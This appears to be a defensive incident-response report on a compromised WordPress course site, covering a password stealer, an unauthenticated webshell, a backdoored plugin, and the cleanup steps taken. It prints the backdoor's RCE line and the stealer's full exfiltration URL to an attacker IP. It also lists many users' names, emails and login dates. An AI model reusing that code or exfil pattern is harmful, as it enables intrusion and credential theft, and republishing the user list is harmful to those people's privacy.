# Skillzversity Security Sweep — 2026-12-15

Sweep run 2026-12-15 ~16:02–16:20 UTC (12:32–12:50 NST). Live: `/home/elajremo/www.skillzversity.com`; staging: `/home/elajremo/public_html/staging`.
Backups/quarantine: `/home/elajremo/recovery-2026-12-15-security-sweep/` (backups/ = wp-config + .htaccess for both sites, mode 600; quarantine/ = fone1 copies + staging woocommerce-broken-backup; reports/ = pattern scans + login list).

## Headline findings

Three malicious files from one June 2026 campaign are now all quarantined:

1. **`wp-content/mu-plugins/.cache.php`** (password stealer) — quarantined earlier today by the legacy-cleanup agent. mtime 2026-06-14. SHA-256 `69d6a387d62b0923eafda695242db0394d4fdfdd74d9be34f510f41ccc71db6d`.
2. **`wp-content/themes/fone1.php`** (NEW find this sweep — full webshell) — "PHP File Manager ver 1.4" (Den1xxx/fone), 77,519 bytes, MD5 `5e2f3b7a83958b1b040a842265da4e39`, SHA-256 `9ae06c41d7fba2e38e3d8905689411d598c9f9158d3a0dec6433e8b3391d382c`, planted **2026-06-15 07:18 UTC** on live AND staging. Config had `authorize: 0` — **no authentication required**: anyone who knew the URL got a full file manager + console + SQL access. Evidence it was used: `wp-content/themes/error_log` shows it executing **2026-06-16 08:52 UTC** (fetching its language file from GitHub). Quarantined both copies (mode 000); URL now returns 404.
3. **`ultimate-shortcode` plugin** (RCE: `system($_SERVER["HTTP_AUTHORIZATION"])`) — mtime 2026-06-15, quarantined earlier today at `/home/elajremo/quarantine-2026-12-15/ultimate-shortcode/`.

Timeline: Jun 14 password stealer → Jun 15 webshell + RCE plugin → Jun 16 webshell executed. One attacker, full compromise from mid-June 2026.

## .cache.php analysis (read-only; destination NOT contacted)

- Hooks `wp_login`; on every successful password login it reads `$_POST["pwd"]` (plaintext password) + username + site URL.
- Exfiltrates via HTTP GET to **`http://45.61.187.50:50001/data.php?name=getshellxxxxeval_okip_<server-IP>.txt&data=<urlencoded "site/wp-login.php,username,password">`** (8s timeout, errors suppressed).
- Exposure window: **2026-06-14 → 2026-12-15** (quarantine today). Every password-based login in that window must be treated as captured. Social (Google/Facebook) logins send no password and were not captured by this file.

## Actions taken

- **Salts/keys rotated** on live AND staging (`wp config shuffle-salts`) — all login cookies invalidated. Verified: home 200, custom login page 200, courses 200 (direct `/wp-login.php` 404 is the pre-existing sv-guard hidden-login behaviour, not breakage).
- **All sessions destroyed** on both sites (676 users had session tokens on live; now 0).
- **Sibling hunt**: WP core checksums pass on both sites (only stray `error_log` files noted); all 4 wordpress.org plugins verify (11 custom sv-* plugins have no wp.org checksums — pattern-scanned instead: all hits benign, e.g. Google JWT `base64_decode`, WPForms vendor code). No other backdoor patterns: no `eval`/shell/`$_REQUEST`-to-include in custom code, no dot-prefixed PHP, uploads PHP files are all silence/index files or Sucuri data stubs (`exit(0)`), no exfil strings (45.61.187.50 / getshell / fone1) anywhere in DB options or post content, cron list contains only recognisable hooks, root `.htaccess` clean (standard WP + security block), SSH `authorized_keys` contains only the deployment key added 2026-12-14, crontabs clean, no fone/.cache copies in other elajremo docroots (preview sites' mu-plugins are clean).
- Staging's inactive `woocommerce-broken-backup` plugin copy moved to quarantine (dead code, removed from web root).
- **Hardening**: `DISALLOW_FILE_EDIT` already `true` on both; `wp-config.php` set to mode 600 on both; PHP execution in `wp-content/uploads/` blocked via new `.htaccess` on both sites (verified: uploads PHP no longer executes, real images still serve 200); XML-RPC already disabled by sv-guard (`disable_xmlrpc=1`, `/xmlrpc.php` returns 404 — verified); hidden login + lockout + user-enumeration blocks already active in sv-guard.
- **Forced password reset**: new mu-plugin `sv-force-password-reset.php` (live + staging). Flagged accounts are logged out on next login and sent to the lost-password flow; flag clears on password reset/change. Verified end-to-end with a temporary test user (redirect fired, sessions destroyed; test user deleted). **48 accounts flagged on live**: the 3 administrators, editor `awesome`, instructors `chikide`, `jessetwo`, `pawrat`, `sampleaccount`, and every user who logged in since 2026-06-14 (43 users; overlaps de-duplicated). Staging elevated accounts flagged too.
- Caches purged (object cache + page cache, both sites). Mail verified working after changes (`wp_mail` test to info@skillzversity.com returned true via the Brevo route). No new PHP fatals since the sweep began; home/courses/login/checkout all respond correctly.

## Account audit

- Administrators (only 3, all known, none created since June 2026): ID 1 `izuchrisa@gmail.com` (Chris, 2025-02-06), ID 8118 `susan` / susan@skillzversity.com (2025-10-30), ID 8120 `eberechi` / susanfromskillzversity@gmail.com (2025-10-30). **No rogue admins.** No elevated-role accounts registered since 2026-06-01.
- Application passwords: none (empty).
- Logins since 2026-06-14 (`tutor_last_login`): **43 users**. Elevated among them: Chris (2026-12-15), eberechi (2026-10-19), instructor jessetwo (2026-08-08). Susan (8118) shows no login in the window but is force-reset anyway. Full list: server `reports/logins-since-2026-06-14.txt` and Appendix below. Note: session-token evidence (41 users) corroborates; users who logged in but whose records rotated out may be undercounted — the forced-reset flag covers the identifiable set, and the mass-reset recommendation below covers the rest.
- Site admin email unchanged (izuchrisa@gmail.com). Paystack live keys present (`pk_live_...1133`) — **Chris should confirm that public key is his**; if not, keys were swapped.

## Passwords / secrets that must change

Forced on next login already (48 accounts): all 3 admins, editor, 4 instructors, 43 window logins (list in Appendix).

Recommended next (needs Chris's decision): **force-reset ALL 1,206 accounts** the same way (flag-on-next-login, so no email flood — each user resets when they next sign in). Reason: fone1 gave full file + database access for six months, so every password hash must be treated as exposed to offline cracking, not just the 43 captured plaintexts.

Because the webshell could read `wp-config.php` and plugin settings, rotate these secrets too (none changed by this sweep): cPanel/WHM password, database password, the shared Skillzversity mailbox password, Brevo API key, Paystack secret key, Gemini API key, Google/Facebook social-login app secrets. Chris should also change his WP password anywhere it was reused (especially izuchrisa@gmail.com) and confirm 2FA on Gmail, cPanel, Namecheap, Paystack, Brevo.

One item for Chris to confirm: phpMyAdmin was used on this account on **2026-07-01** (template-compile traces). If that wasn't Chris, the attacker accessed the database directly — say so and the DB password rotation becomes urgent-first.

## Wordfence

Wordfence 8.2.2 was **already installed and active before this sweep** (not installed by me; Chris's install decision is moot — it's there). Its WAF has been **disabled since 2026-07-13** (Wordfence's own severity-100 issue). A scan ran today 11:59 UTC and flagged only plugin upgrades + the disabled WAF — it did **not** flag fone1.php, so do not rely on it alone. Pending updates: Wordfence 9.2.1, WooPayments 11.3.1, Paystack gateway 5.9.0. Recommended (Chris's go-ahead): update Wordfence, enable the WAF (learning mode first, then enabled), run a full scan, and enable scheduled scans + email alerts.

## Recommended next steps (in order)

1. Chris, Eberechi, Susan: sign in and complete the forced password reset today (new unique passwords; Chris first).
2. Approve flagging all 1,206 accounts for reset-on-next-login.
3. Rotate the server/mail/payment/API secrets listed above; confirm Paystack `pk_live_...1133` is Chris's; confirm whether the 2026-07-01 phpMyAdmin use was his.
4. Approve Wordfence update + WAF enablement + full scan.
5. Consider removing inactive themes (ipsum on live; tutorstarter on staging) to shrink attack surface.
6. Before any public relaunch of the Elajuase/Strip of Gaza previews (same hosting account the webshell could browse), run the same sweep + credential rotation there (already on the pending list).
7. Report the exfil IP `45.61.187.50:50001` to the hosting provider / block it at Cloudflare or CSF if desired (not contacted during this sweep).

## Appendix — 43 users with logins since 2026-06-14 (all force-flagged)

8925 otucourage969gmailcom (2026-06-18) · 8863 tmercy (2026-06-19) · 8326 glory (2026-06-25) · 8056 chuks (2026-07-08) · 8230 anthonia (2026-07-11) · 8655 gentleruth (2026-07-14) · 8624 funmilayochara@gmail.com (2026-07-17) · 4474 jessetwo, instructor (2026-08-08) · 8545 mide (2026-08-10) · 8695 amr_excel (2026-08-10) · 9116 benita (2026-08-24) · 8058 goody (2026-08-27) · 8900 adeniyichristianah2021gmailcom (2026-08-27) · 8252 wendy (2026-08-28) · 8501 ngozi (2026-08-31) · 9413 maryson (2026-08-31) · 9414 testy (2026-09-02) · 8858 love555 (2026-09-05) · 8869 evansdom344 (2026-09-13) · 8725 premob05 (2026-09-17) · 9091 obindim (2026-09-29) · 8610 miracle (2026-10-01) · 8274 adegoke-mariam-ayodele (2026-10-01) · 8473 godwinesther080gmailcom (2026-10-06) · 8915 chizion (2026-10-13) · 8945 ololadetemitope221gmailcom (2026-10-18) · 8120 eberechi, admin (2026-10-19) · 8894 nemerem56 (2026-10-20) · 9415 snazzy (2026-10-25) · 8376 kinang (2026-10-28) · 8805 sterling1 (2026-10-29) · 9416 okoroebube12234 (2026-11-05) · 8081 igbolezucgmailcom (2026-11-26) · 8134 thejosephdaniel7 (2026-11-27) · 8498 lambert (2026-12-04) · 8235 kaluvictor853 (2026-12-07) · 8372 adaeze (2026-12-07) · 8986 royalprecious23 (2026-12-09) · 8897 marty (2026-12-13) · 1 izuchrisa@gmail.com, admin (2026-12-15) · 8535 vic_valour84 (2026-12-15) · 8638 ot (2026-12-15) · 9061 moromoke (2026-12-15).

Also flagged (elevated, no window login): 8118 susan (admin), 4239 awesome (editor), 3792 chikide, 8233 pawrat, 9162 sampleaccount (instructors).
